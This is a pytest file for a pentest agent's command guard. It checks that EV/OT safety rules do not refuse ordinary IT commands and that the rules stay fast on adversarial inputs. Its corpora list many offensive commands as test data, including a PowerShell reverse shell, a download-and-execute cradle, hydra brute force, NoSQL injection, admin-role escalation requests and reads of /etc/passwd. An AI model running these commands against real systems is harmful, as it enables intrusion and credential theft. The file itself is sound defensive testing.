"""No IT false positive from the EV / OT defence-in-depth rules of execution_guard.

classify() runs for EVERY campaign. The EV / OT rules (ev-destructive-operation, ot-*) must therefore never refuse an
ordinary IT pentest command. The corpus below is reviewer B's reproduction corpus (77 + 32 commands, revB/eg
corpus.py and corpus2.py: 50 + 21 refusals on the Universal candidate, 56 of them by the EV/OT rules; 0 on
production) plus further realistic IT commands that share a word with an EV/OT verb. Expected: no EV/OT label on any of them, and every verdict
identical to production (production refuses none of them; the production rules are unchanged).

Deliberately NOT restored from Universal (product decisions, not part of this check): the denial-of-service rule and
the azure-devops-shell rule — load generators and shell commands toward dev.azure.com keep their production verdict.
"""
import os
import time

import pytest

from src.execution_guard import _RULES, classify

EV_OT_LABELS = {
    "ev-destructive-operation",
    "ot-modbus-write",
    "ot-s7-control",
    "ot-bacnet-write",
    "ot-control-operate",
    "ot-destructive-generic",
}
PROD_LABELS = {
    "credential-bruteforce-unbounded",
    "socket-read-without-eof",
    "portscan-full-range",
    "fuzzing-huge-wordlist",
    "follow-stream-never-returns",
    "sqlmap-heavy",
}

# Reviewer B corpus.py (77 commands) — web IT write paths, shell variables, python download/upload/operate, ADO,
# load generators, IoT/IT appliance endpoints.
REVIEWER_B_CORPUS = [
    'curl -s -X POST http://10.0.0.5:3000/rest/user/reset-password -H \'Content-Type: application/json\' -d \'{"email":"admin@juice-sh.op","answer":"x","new":"a","repeat":"a"}\'',
    "curl -s -X POST http://target/api/users/update -d 'id=1&role=admin'",
    'curl -s -X PUT http://target/api/profile/update --json \'{"name":"x"}\'',
    'curl -s -X POST http://target/admin/restart',
    "curl -s http://target/api/schedule -d 'cron=* * * * *'",
    "curl -s -d 'q=1' http://target/api/limit",
    "curl -s -X POST https://idp.example/oauth/claims -d 'token=abc'",
    'curl -s -X POST https://api.example/v1/password/reset -d email=a@b.c',
    "curl -sk -X POST https://target/wp-json/wp/v2/users/1 -d 'roles=administrator'",
    'curl -s -X POST https://target/api/v2/certificates -d @csr.json',
    'curl -s -X DELETE https://target/api/commands/42',
    'curl -s -X POST http://target/graphql -d \'{"query":"mutation{update(id:1)}"}\'',
    'curl -s http://target/user/update?id=1 -X POST',
    "wget --post-data='a=1' http://target/account/reset",
    'curl -s -X POST http://jenkins:8080/restart',
    'curl -s -X POST http://jenkins:8080/safeRestart',
    'curl -s -X POST http://target/actuator/restart',
    'curl -s -X POST http://target/actuator/shutdown',
    "curl -s 'http://target/index.php?r=site/update' -d 'x=1'",
    'echo $SHELL',
    'export PATH=$PATH:/opt/bin; echo $SSH_AUTH_SOCK',
    'python3 -c \'import os; print(os.environ["SECRET"])\' ; echo $FOO',
    'curl -s http://target/ -H "Cookie: session=$SESSION"',
    'for i in $(seq 1 5); do echo $i; done',
    'echo $FLAG',
    'psql -c \'select 1\' "$DATABASE_URL"',
    'printf \'%s\' "$SALT"',
    "python3 -c 'from app import ops; ops.operate(1)'",
    'python3 exploit.py --operate',
    'python3 -c \'import boto3; s3=boto3.client("s3"); s3.download_file("b","k","f")\'',
    'python3 -c \'from smb.SMBConnection import SMBConnection; c.download("x")\'',
    'python3 -c \'import ftplib; f=ftplib.FTP("t"); f.upload("a")\'',
    'python3 -c \'client.upload("/tmp/x")\'',
    'smbclient //t/share -c \'get a\' ; python3 -c \'sftp.download("/etc/passwd")\'',
    "impacket-smbclient -c 'download x'",
    'python3 -c \'import requests; r=requests.post("http://t/api", json={"setpoint": 1})\'',
    "grep -r 'setpoint=' /loot",
    'python3 tool.py --db-upload',
    "msfconsole -q -x 'use exploit/x; set RHOSTS t; run'",
    'git clone https://dev.azure.com/contoso/proj/_git/repo',
    'git ls-remote https://user@dev.azure.com/contoso/proj/_git/repo',
    'curl -s https://contoso.visualstudio.com/_apis/projects',
    'trufflehog git https://dev.azure.com/org/p/_git/r',
    'grep -ri dev.azure.com /loot/config',
    'nuclei -u https://dev.azure.com/org -t exposures/',
    'ab -n 1000 -c 10 http://target/',
    'ab -n 100 -c 10 http://target/',
    'wrk -c 1000 -t4 -d10s http://target/',
    'hey -n 2000 http://target/',
    'ping -c 3 -f target',
    'ping -c 3 target',
    'hping3 -S -p 80 -c 3 target',
    'siege -c 2 -r 1 http://target/',
    'stress-ng --version',
    'nmap -sV -p 1-1000 target',
    'grep -i slowloris /usr/share/nmap/scripts/*.nse',
    'ls /usr/share/nmap/scripts | grep http-slowloris',
    'searchsploit siege',
    'cat findings.md | grep hulk',
    'curl -s -X POST http://target/api/device/reboot',
    'curl -s http://router/cgi-bin/firmware_update.cgi',
    'curl -s -X POST http://router/goform/factory_reset',
    'curl -s http://target/device-reset',
    'tput reset',
    "python3 -c 'print(1)' --format json",
    'echo "crob=1"',
    "python3 -c 'x.write_area(1)'",
    'python3 -c \'from django.core.files.storage import default_storage; default_storage.upload("x")\'',
    'aws s3 cp s3://bucket/key . && python3 -c \'b.download("k")\'',
    "rclone copy remote: . ; python3 -c 'gdrive.download(file_id)'",
    'python3 -c "import json; d={\'operation\':\'write_file\'}"',
    "jq '.operation' x.json",
    'curl -s -X POST http://t/api/ -d \'{"operation":"write_note"}\'',
    'kubectl rollout restart deploy/x --dry-run=client',
    'python3 -c \'import subprocess; subprocess.run(["ls"])\' ; echo $Sx',
    "echo 'Price: $FREE'",
    'hashcat -m 0 hash.txt --show ; echo $SA',
]

# Reviewer B corpus2.py (32 commands) — PowerShell, VBScript, encoded parameters, fuzzing, compression, mentions.
REVIEWER_B_CORPUS2 = [
    'powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(\'10.0.0.1\',4444);$sm=$client.GetStream();[byte[]]$bt=0..65535|%{0}"',
    'powershell -c "$sp = Get-Process; $fs = [IO.File]::OpenRead(\'x\')"',
    "evil-winrm -i t -u a -p b -c '$sd = Get-Acl C:\\'",
    'echo \'Set o = CreateObject("WScript.Shell"): o.Run "calc"\' > p.vbs',
    'msfvenom -p windows/exec CMD=calc -f hta-psh -o x.hta; grep CreateObject x.hta',
    "curl -s 'http://t/rest/products/search?q=x' ",
    "curl -s 'http://t/login' -d 'username[%24ne]=x&password[%24ne]=y'",
    "curl -s 'http://t/api?filter=%24SA'",
    "sqlmap -u 'http://t/api/update?id=1' --data 'id=1' --batch",
    "ffuf -X POST -d 'email=FUZZ' -u http://t/password/reset -w users.txt -mc 200",
    "hydra -L u -P p t http-post-form '/user/reset:u=^USER^&p=^PASS^:F=bad' -t 4",
    'curl -s -X POST http://t/api/v1/token -d grant_type=client_credentials',
    'curl -s -X POST http://t/api/v1/login -d user=a',
    'curl -s http://t/api/v1/reset',
    'curl -s -X POST http://gitlab/api/v4/projects/1/pipeline_schedules -d x=1',
    'curl -s -X POST http://t/api/rate-limit-test -d a=1',
    'curl -s -X PUT http://k8s:6443/api/v1/namespaces/default/configmaps/x/update -d @x',
    'curl -s -X POST http://t/oauth2/claims -d a',
    'curl -s -X POST http://t/api/certificates -d @x',
    'python3 -c \'from huggingface_hub import hf_hub_download; hf_hub_download("r","f")\'',
    "python3 -c 'requests.get(u).raw.download(1)'",
    'python3 -c \'import zlib; c.compress(b"x")\'',
    'python3 -c \'zlib.compress(b"x")\'',
    'python3 -c \'import lzma; lzma.compress(b"x")\'',
    'gzip -c a > b; python3 -c \'import gzip; gzip.compress(b"x")\'',
    "mysql -e 'select 1' # db download",
    "echo 'set_point: 3'",
    "gdb -batch -ex 'info registers' ./bin ; python3 -c 'write_registers(1)'",
    'cat /etc/hosts; echo operate',
    'curl -s http://t/firmware-upgrade',
    'curl -s http://t/admin/firmware_update.html',
    'nuclei -u http://t -tags dos',
]

# Additional realistic IT commands sharing a word with an EV/OT construction.
EXTRA_IT = [
    'searchsploit slowloris',
    'python3 -c \'import boto3; boto3.client("s3").upload_file("a","b","k")\'',
    'python3 -c \'from google.cloud import storage; storage.Client().bucket("b").blob("k").upload_from_filename("x")\'',
    'cscript //nologo p.vbs ; echo \'Set fso = CreateObject("Scripting.FileSystemObject")\'',
    "sqlmap -u 'http://t/item?id=1' --batch --level 1 --risk 1",
    'hydra -L users.txt -P /opt/darkmoon/wordlists/tiny.txt -t 4 ssh://10.0.0.5',
    "hydra -l admin -P /opt/darkmoon/wordlists/tiny.txt 10.0.0.5 http-post-form '/rest/user/reset-password:email=^USER^&new=^PASS^:F=error'",
    'curl -s -X POST http://t/api/settings/update -H \'Authorization: Bearer x\' --data-raw \'{"role":"admin"}\'',
    'curl -s -X POST http://t/api/v1/users/42/update --json \'{"is_admin":true}\'',
    "curl -s -X POST http://t/api/account/limit -d 'max=999999'",
    "curl -s -X POST http://t/admin/scheduler/schedule -d 'job=x'",
    "curl -s -X POST http://t/api/jwt/claims -d 'sub=admin'",
    'curl -s -X POST http://t/manager/restart -u tomcat:tomcat',
    'powershell -ep bypass -c "$SC = New-Object Net.WebClient; $SC.DownloadString(\'http://10.0.0.1/a.ps1\') | IEX"',
    'powershell -c "$FS = [IO.File]::ReadAllBytes(\'C:\\x\'); $FE = 1"',
    "bash -c 'echo $SHLVL $FUNCNAME'",
    'python3 -c \'import bz2; bz2.compress(b"x")\'',
    'python3 -c \'import paramiko; s=paramiko.SSHClient(); sftp=s.open_sftp(); sftp.get("/etc/passwd","p")\' ; echo db download done',
    'python3 -c \'from azure.storage.blob import BlobClient; BlobClient.from_connection_string(c,"b","k").upload_blob(d)\'',
    "python3 -c 'from app.workflow import Engine; Engine().operate(job)'",
    'python3 -c \'cfg={"setpoint": 21}; print(cfg)\'',
    'python3 -c "import json; print(json.dumps({\'operation\':\'write_config\'}))"',
    'python3 -c \'import win32com.client as w; w.Dispatch("WScript.Shell")\'; echo \'Set x = CreateObject("MSXML2.XMLHTTP")\'',
    'curl -s http://t/api/firmware/latest',
    'curl -s http://t/support/factory-reset-guide.pdf -o guide.pdf',
    "curl -s -X POST http://t/api/v2/device/restart -d '{}'",
    'git clone https://dev.azure.com/contoso/proj/_git/infra && trufflehog filesystem infra',
    'az devops project list --organization https://dev.azure.com/contoso',
    'curl -s https://dev.azure.com/contoso/_apis/projects?api-version=7.1 -u :$PAT',
    'nuclei -u http://t -tags dos -severity critical',
    "grep -rn 'write_register\\|plc_stop' /loot/strings.txt",
    "strings firmware.bin | grep -i -E 'ocpp|factory_reset'",
]

# Counter-audit F3 (MAJ-1): IT commands the first version of these rules refused.
F3_CORPUS = [
    'curl -s -X POST https://www.chargepoint.com/api/v1/reset-password -d \'{"email":"a@b.c"}\'',
    "curl -s -X POST https://evse.example.com/update -d 'name=x'",
    'curl -k -X POST https://csms.lab.local/api/users/update -d \'{"role":"admin"}\'',
    "curl -k https://ganeti.lab:5080/2/instances/web1/reboot -X POST -u rapi-user:pw -d '{}'",
    'grep -rn rapi $HOME/notes.txt',
    'rapi=$(curl -s https://api.x/v1); echo $rapi',
    'pwsh -c \'$w=New-Object Newtonsoft.Json.JsonTextWriter($sw); $w.WritePropertyName("a")\'',
    'python3 -c \'import json; w=Utf8JsonWriter(); w.WritePropertyName("x")\'',
    'curl -s https://target/api/reset_controller',
    "grep -rn '/restart-controller' /tmp/app/routes",
    'curl -s http://10.0.0.5:20000/firmware-update -X POST -F f=@x.bin',
    'nmap -sV -p 102,502,20000 10.0.0.0/24',
    'curl -X POST https://ied.example.com/factory-reset -d x',
    "curl -X POST https://rtu.corp/api/setpoint -d 'setpoint=5'",
    'echo \'[2,"1","Reset",{}]\' > /tmp/ocpp-sample.json',
    'jq \'.[] | select(.action=="Reset")\' /tmp/ocpp.json',
    "curl -X POST https://openevse.local/r -d 'json=1&rapi=$GS'",
    "curl https://x/api/mms/send -d 'operate(1)'",
    'unzip -l fw.zip | grep -i plc_restart',
    "curl -s 'http://10.0.0.2/cgi-bin/luci/admin/system/flashops' -d 'step=1' # ocpp router",
    "ffuf -u https://csms.lab/FUZZ -w words.txt -X POST -d 'a=1' -mc 200",
    'kubectl rollout restart deployment/csms-api',
    "curl -X POST -d '' https://app.example/limit?x=1  # evse research notes",
    "python3 -c 'lib.write_registers(addr, vals, unit=1)'",
]

# Further realistic IT commands around the same words (rapi, csms, chargepoint, reset, WriteProperty, operate…).
EXTRA_IT_2 = [
    "curl -k -X POST https://ganeti.corp:5080/2/instances/db1/shutdown -u rapi:secret -d '{}'",
    'gnt-instance reboot web1 ; curl -k https://ganeti:5080/2/info --user rapi:x',
    "curl -s 'https://target/search?rapi=$SA'",
    'export RAPI_USER=admin; curl -u $RAPI_USER:x https://ganeti:5080/2/nodes',
    "curl -s -X POST https://csms.example.com/login -d 'user=admin&pass=admin'",
    'curl -s -X PUT https://api.chargepoint.com/v2/account/profile --json \'{"name":"x"}\'',
    'curl -s -X DELETE https://csms.lab.local/api/users/42',
    "curl -s -X POST https://csms.lab/api/stations/CP1/reset -H 'Authorization: Bearer x' -d '{}'",
    'nuclei -u https://csms.lab.local -tags exposure,misconfig -severity high',
    "sqlmap -u 'https://chargepoint-portal.example/api/reset?token=1' --batch --level 1",
    "hydra -l admin -P /opt/darkmoon/wordlists/tiny.txt csms.lab.local https-post-form '/login:u=^USER^&p=^PASS^:F=bad' -t 2",
    'testssl.sh --quiet csms.lab.local:443',
    "curl -s -X POST https://target/password/reset -d 'email=victim@x'",
    "curl -s -X POST https://target/api/v1/reset_password -d 'token=AAA&new=x'",
    "curl -s -X POST https://target/api/system/reset -d '{}'",
    "curl -s -X POST https://target/api/router/factory-reset -d 'confirm=1'",
    'curl -s -X POST https://target/api/firmware/upgrade -F file=@fw.bin',
    "curl -s -X POST https://k8s.corp/apis/apps/v1/namespaces/x/deployments/plc-exporter/restart -d '{}'",
    'python3 -c \'import json,sys; w=json.JSONEncoder(); print(w.encode({"WriteProperty": 1}))\'',
    'pwsh -c \'$writer.WritePropertyName("id"); $writer.WriteValue(1)\'',
    'dotnet script -e \'writer.WritePropertyName("x");\'',
    "python3 -c 'from workflows import engine; engine.operate(job_id=1)'",
    "python3 -c 'from thermostat_api import Client; Client().set(setpoint=21)'",
    "python3 -c 'class S: pass; s=S(); s.setpoint = 3; print(s.setpoint)'",
    "echo 'ctlVal: true' >> notes.yaml",
    "grep -rn 'DirectOperate\\|SelectBeforeOperate' ./firmware/squashfs-root",
    "strings fw.bin | grep -i -E 'write_register|plc_stop|WriteProperty|ocpp'",
    'cat capture.txt | grep \'"RemoteStartTransaction"\'',
    'printf \'[2,"1","Reset",{}]\' > /tmp/sample-call.json',
    'python3 -c \'import zlib, snap7_notes; zlib.compress(b"x")\'',
    'python3 -c \'import boto3; boto3.client("s3").download_file("b","k","f")\' ; grep snap7 /loot/requirements.txt',
    "python3 -c 'c.write_register(0, 1)'  # emulator scratch",
    'echo "\\$FE is a price in some locale" | nc -q1 10.0.0.5 7',
    'nc -zv csms.lab.local 443 8080 8443',
    "websocat -1 ws://csms.lab.local:8080/ws -H 'X-Test: 1' < /dev/null",
]

# Audit F2 (lot X1, 03/12/2026): moved OUT of the IT corpus. A raw send to Modbus port 502 is no longer an "IT command
# that merely shares a word with an OT verb": execute_command now refuses any emission toward an OT process port, for
# every agent (execution_guard_otport, label ot-process-port). Pinned here as refused, and never by an EV/OT WRITE label.
F2_RECLASSIFIED = {
    'python3 -c "from pwn import *; r=remote(\'10.0.0.5\',502); r.send(b\'x\')"': "ot-process-port",
}

IT_CORPUS = REVIEWER_B_CORPUS + REVIEWER_B_CORPUS2 + EXTRA_IT + F3_CORPUS + EXTRA_IT_2

# Production refusals keep their production label (the EV/OT rules come after them and never shadow them).
PROD_REFUSED = {
    "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5": "credential-bruteforce-unbounded",
    "nmap -sS -p- 10.0.0.5": "portscan-full-range",
    "sqlmap -u 'http://t/api/update?id=1' --data 'id=1'": "sqlmap-heavy",
    "ffuf -u http://t/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt": "fuzzing-huge-wordlist",
    "tail -f /var/log/ocpp.log": "follow-stream-never-returns",
}


def test_corpus_size():
    assert len(REVIEWER_B_CORPUS) == 77 and len(REVIEWER_B_CORPUS2) == 32
    assert len(F3_CORPUS) + len(F2_RECLASSIFIED) >= 10 and len(EXTRA_IT_2) >= 30
    assert len(set(IT_CORPUS)) == len(IT_CORPUS) >= 80


@pytest.mark.parametrize("command", IT_CORPUS)
def test_it_command_is_not_refused_by_ev_ot_rules(command):
    assert classify(command).label not in EV_OT_LABELS, (command, classify(command).label)


@pytest.mark.parametrize("command", IT_CORPUS)
def test_it_command_keeps_its_production_verdict(command):
    """Production refuses none of the corpus; only production labels may ever appear here."""
    v = classify(command)
    assert not v.blocked, (command, v.label)


@pytest.mark.parametrize("command,label", sorted(F2_RECLASSIFIED.items()))
def test_f2_reclassified_command_is_refused_by_the_ot_port_rule_only(command, label):
    v = classify(command)
    assert v.blocked and v.label == label, (command, v.label)


@pytest.mark.parametrize("command,label", sorted(PROD_REFUSED.items()))
def test_production_refusals_are_unchanged(command, label):
    assert classify(command).label == label
    assert label in PROD_LABELS


# ── Linear time: every EV/OT rule on 50 KB adversarial inputs (the first version took 11 s on "rapi" + spaces) ──────
_N = 50 * 1024
ADVERSARIAL = {
    "rapi_spaces": "rapi" + " " * _N + "$",
    "rapi_quotes": "curl " + "rapi\"'= " * (_N // 8),
    "rapi_params": "curl http://e/r?" + "rapi=%24G&" * (_N // 11),
    "import_spaces": "python3 -c 'import " + " " * _N,
    "import_names": "python3 -c 'import " + "write_single_coil " * (_N // 18),
    "ocpp_open": "[2,'" + "x" * _N,
    "ocpp_repeat": "printf '" + "[2,\"a\"," * (_N // 8) + "' | websocat ws://t",
    "rapi_frames": "printf '$FA' | " * (_N // 16) + "nc t 1",
    "quotes": "'\"" * (_N // 2),
    "backslashes": "\\" * (_N // 2),
    "pipes": "|" * _N,
    "dash_d": "curl " + "-d " * (_N // 3) + " http://a/ocpi/x/commands",
    "urls": "curl -X POST " + "http://a/ocpi/b/c " * (_N // 18),
    "slashes": "curl -d x http://a" + "/" * _N,
    "segments": "curl -X PUT http://a/" + "ocpi/" * (_N // 5),
    "bash_c": "bash -c '" * (_N // 9),
    "operate": "python3 -c '" + "operate (" * (_N // 9),
    "setpoint": "python3 -c 'setpoint" + " " * _N + "x",
    "writeproperty": "python3 -c 'WriteProperty" + "a" * _N,
    "send": "iec104-client send" + " =" * (_N // 2) + "C",
    "statements": "python3 -c x; " * (_N // 14),
    "comments": "#" * _N,
    "import_list": "python3 -c 'from m import " + "a, " * (_N // 3),
    "import_as": "python3 -c 'from m import " + "xas as y, " * (_N // 10) + "Z",
    "import_words": "python3 -c 'import " + "as" * (_N // 2),
    "seg_rapi": "curl -d x http://e/r " + "rapi=$" * (_N // 6),
}
EV_OT_RULES = [(label, rx) for label, rx, _w, _i in _RULES if label in EV_OT_LABELS]


def _best_of(fn, arg, runs=3):
    best = 1e9
    for _ in range(runs):
        t = time.perf_counter()
        fn(arg)
        best = min(best, time.perf_counter() - t)
    return best

# Perf budgets. DM_PERF_SLACK (CI sets 2 for slower hosted runners; unset locally = 1) tolerates hosted-runner
# variance while the local gate stays tight. classify() evaluates every rule, so its budget is ~3x a single
# rule's (measured ~56 ms locally; the point is linear time, not an absolute SLA: the first version took 11 s).
_SLACK = float(os.environ.get("DM_PERF_SLACK", "1") or 1)
_RULE_BUDGET = 0.2 * _SLACK
_CLASSIFY_BUDGET = 0.6 * _SLACK


def test_every_ev_ot_rule_is_present():
    assert {label for label, _ in EV_OT_RULES} == EV_OT_LABELS


@pytest.mark.parametrize("label,rx", EV_OT_RULES, ids=[label for label, _ in EV_OT_RULES])
@pytest.mark.parametrize("name", sorted(ADVERSARIAL))
def test_rule_is_linear_on_50kb_adversarial_input(label, rx, name):
    elapsed = _best_of(rx.search, ADVERSARIAL[name])
    assert elapsed < _RULE_BUDGET, (label, name, round(elapsed, 3))


@pytest.mark.parametrize("name", sorted(ADVERSARIAL))
def test_classify_is_fast_on_50kb_adversarial_input(name):
    assert _best_of(classify, ADVERSARIAL[name]) < _CLASSIFY_BUDGET, name
